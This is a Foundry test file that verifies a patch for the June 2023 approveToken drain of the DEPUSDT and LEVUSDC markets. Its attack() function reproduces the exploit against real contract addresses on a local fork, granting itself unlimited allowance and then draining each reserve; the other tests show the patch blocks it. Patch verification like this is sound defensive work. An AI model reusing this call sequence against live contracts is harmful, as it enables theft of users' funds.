// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Vortex DEPUSDT / LEVUSDC approveToken drain (June 2023).
//
// The fix (patch/fix.diff): CurveSwap.approveToken changes from public to internal on
// both money-market implementations. The patched runtimes in patch/runtime/<address>.hex
// are that source compiled with each contract's on-chain compiler settings; they are
// built by crypto-training's scripts/build-poc-patch.mjs and are the bytes the EVM
// Playground etches in "Patched" mode. The proxies delegatecall these implementations,
// so the etch is applied to the implementations, not the proxy addresses.
//
// Run: _shared/run_poc.sh 2023-06-DEPUSDT_LEVUSDC_exp -vv

interface IErc20Bal {
    function balanceOf(address who) external view returns (uint256);
    function transferFrom(address sender, address recipient, uint256 amount) external;
    function allowance(address owner, address spender) external view returns (uint256);
}

interface IProxyApprove {
    function approveToken(address token, address spender, uint256 amount) external returns (bool);
}

/// The markets' own ERC-20 share-token functions (DepToken / LevToken).
interface IMarketShares {
    event Approval(address indexed owner, address indexed spender, uint256 amount);
    function approve(address spender, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function balanceOf(address owner) external view returns (uint256);
}

contract DEPUSDT_LEVUSDC_PatchTest is Test {
    IErc20Bal constant USDT = IErc20Bal(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IErc20Bal constant USDC = IErc20Bal(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IProxyApprove constant PROXY_DEP = IProxyApprove(0x7b190a928Aa76EeCE5Cb3E0f6b3BdB24fcDd9b4f);
    IProxyApprove constant PROXY_LEV = IProxyApprove(0x2a2b195558cF89AA617979ce28880BbF7e17bc45);
    address constant DEP_IMPL = 0x94290106D2A32Bc89BE9f1c3a3f3394F64578AA6;
    address constant LEV_IMPL = 0x27C55a6bd85e79C70C9B2CAA003D55A2EcE01565;

    uint256 constant DEP_RESERVE = 69_961_509_697;
    uint256 constant LEV_RESERVE = 36_142_023_929;

    string constant PATCHED_DEP = "patch/runtime/0x94290106d2a32bc89be9f1c3a3f3394f64578aa6.hex";
    string constant PATCHED_LEV = "patch/runtime/0x27c55a6bd85e79c70c9b2caa003d55a2ece01565.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_484_161);
        vm.label(address(USDT), "USDT");
        vm.label(address(USDC), "USDC");
        vm.label(address(PROXY_DEP), "ProxyDEPUSDT");
        vm.label(address(PROXY_LEV), "ProxyLEVUSDC");
        vm.label(DEP_IMPL, "DepErc20");
        vm.label(LEV_IMPL, "LevErc20");
    }

    function _applyPatch() internal {
        vm.etch(DEP_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_DEP))));
        vm.etch(LEV_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_LEV))));
    }

    /// The DeFiHackLabs attack from test/DEPUSDT_LEVUSDC_exp.sol, same calls.
    function attack() external {
        PROXY_DEP.approveToken(address(USDT), address(this), type(uint256).max);
        USDT.transferFrom(address(PROXY_DEP), address(this), USDT.balanceOf(address(PROXY_DEP)));

        vm.roll(17_484_167);

        PROXY_LEV.approveToken(address(USDC), address(this), type(uint256).max);
        USDC.transferFrom(address(PROXY_LEV), address(this), USDC.balanceOf(address(PROXY_LEV)));
    }

    /// Control: the unpatched markets are drained (same attack, same fork block).
    function test_vulnerable_drainsBothReserves() public {
        assertEq(USDT.balanceOf(address(PROXY_DEP)), DEP_RESERVE, "fork USDT reserve");
        assertEq(USDC.balanceOf(address(PROXY_LEV)), LEV_RESERVE, "fork USDC reserve");

        this.attack();

        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(this)), 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC", USDC.balanceOf(address(this)), 6);
        assertEq(USDT.balanceOf(address(this)), DEP_RESERVE, "attacker took the USDT reserve");
        assertEq(USDC.balanceOf(address(this)), LEV_RESERVE, "attacker took the USDC reserve");
        assertEq(USDT.balanceOf(address(PROXY_DEP)), 0, "DEPUSDT market emptied");
        assertEq(USDC.balanceOf(address(PROXY_LEV)), 0, "LEVUSDC market emptied");
    }

    /// The patched implementations: the same attack reverts and both reserves stay.
    function test_patched_exploitBlocked() public {
        _applyPatch();

        vm.expectRevert(bytes(""));
        this.attack();

        // The combined attack reverts on the first market, so also send the
        // second market's approveToken on its own.
        vm.expectRevert(bytes(""));
        PROXY_LEV.approveToken(address(USDC), address(this), type(uint256).max);

        emit log_named_decimal_uint("patched: ProxyDEPUSDT USDT", USDT.balanceOf(address(PROXY_DEP)), 6);
        emit log_named_decimal_uint("patched: ProxyLEVUSDC USDC", USDC.balanceOf(address(PROXY_LEV)), 6);
        assertEq(USDT.balanceOf(address(PROXY_DEP)), DEP_RESERVE, "USDT reserve untouched");
        assertEq(USDC.balanceOf(address(PROXY_LEV)), LEV_RESERVE, "USDC reserve untouched");
        assertEq(USDT.balanceOf(address(this)), 0, "attacker gained no USDT");
        assertEq(USDC.balanceOf(address(this)), 0, "attacker gained no USDC");
        assertEq(USDT.allowance(address(PROXY_DEP), address(this)), 0, "no USDT allowance");
        assertEq(USDC.allowance(address(PROXY_LEV), address(this)), 0, "no USDC allowance");
    }

    /// Honest use of the patched implementations: a holder approves a spender on the
    /// markets' share tokens through the proxies. The calls still dispatch to the
    /// etched DepErc20 / LevErc20, while the removed approveToken entry reverts.
    /// (approveToken's legitimate callers are the internal Curve swaps inside
    /// borrow/redeem/rebalance; the fork snapshot only holds the state the attack
    /// touched, so those full flows cannot run here.)
    function test_patched_shareApprovalsStillWork() public {
        _applyPatch();
        address holder = makeAddr("holder");
        address spender = makeAddr("spender");
        IMarketShares[2] memory markets = [IMarketShares(address(PROXY_DEP)), IMarketShares(address(PROXY_LEV))];

        for (uint256 i; i < 2; ++i) {
            IMarketShares m = markets[i];
            vm.expectEmit(true, true, false, true, address(m));
            emit IMarketShares.Approval(holder, spender, 1_000e6);
            vm.prank(holder);
            assertTrue(m.approve(spender, 1_000e6), "approve returns true");
            assertEq(m.allowance(holder, spender), 1_000e6, "share allowance stored");

            vm.prank(holder);
            m.approve(spender, 0);
            assertEq(m.allowance(holder, spender), 0, "share allowance reset");
            assertEq(m.balanceOf(holder), 0, "no shares minted");
        }

        // The removed external entry stays unreachable, even for a plain user.
        vm.prank(holder);
        vm.expectRevert(bytes(""));
        PROXY_DEP.approveToken(address(USDT), holder, 1);

        assertEq(USDT.allowance(address(PROXY_DEP), holder), 0, "no USDT allowance");
        assertEq(USDT.balanceOf(address(PROXY_DEP)), DEP_RESERVE, "USDT still in the market");
        assertEq(USDC.balanceOf(address(PROXY_LEV)), LEV_RESERVE, "USDC still in the market");
    }
}
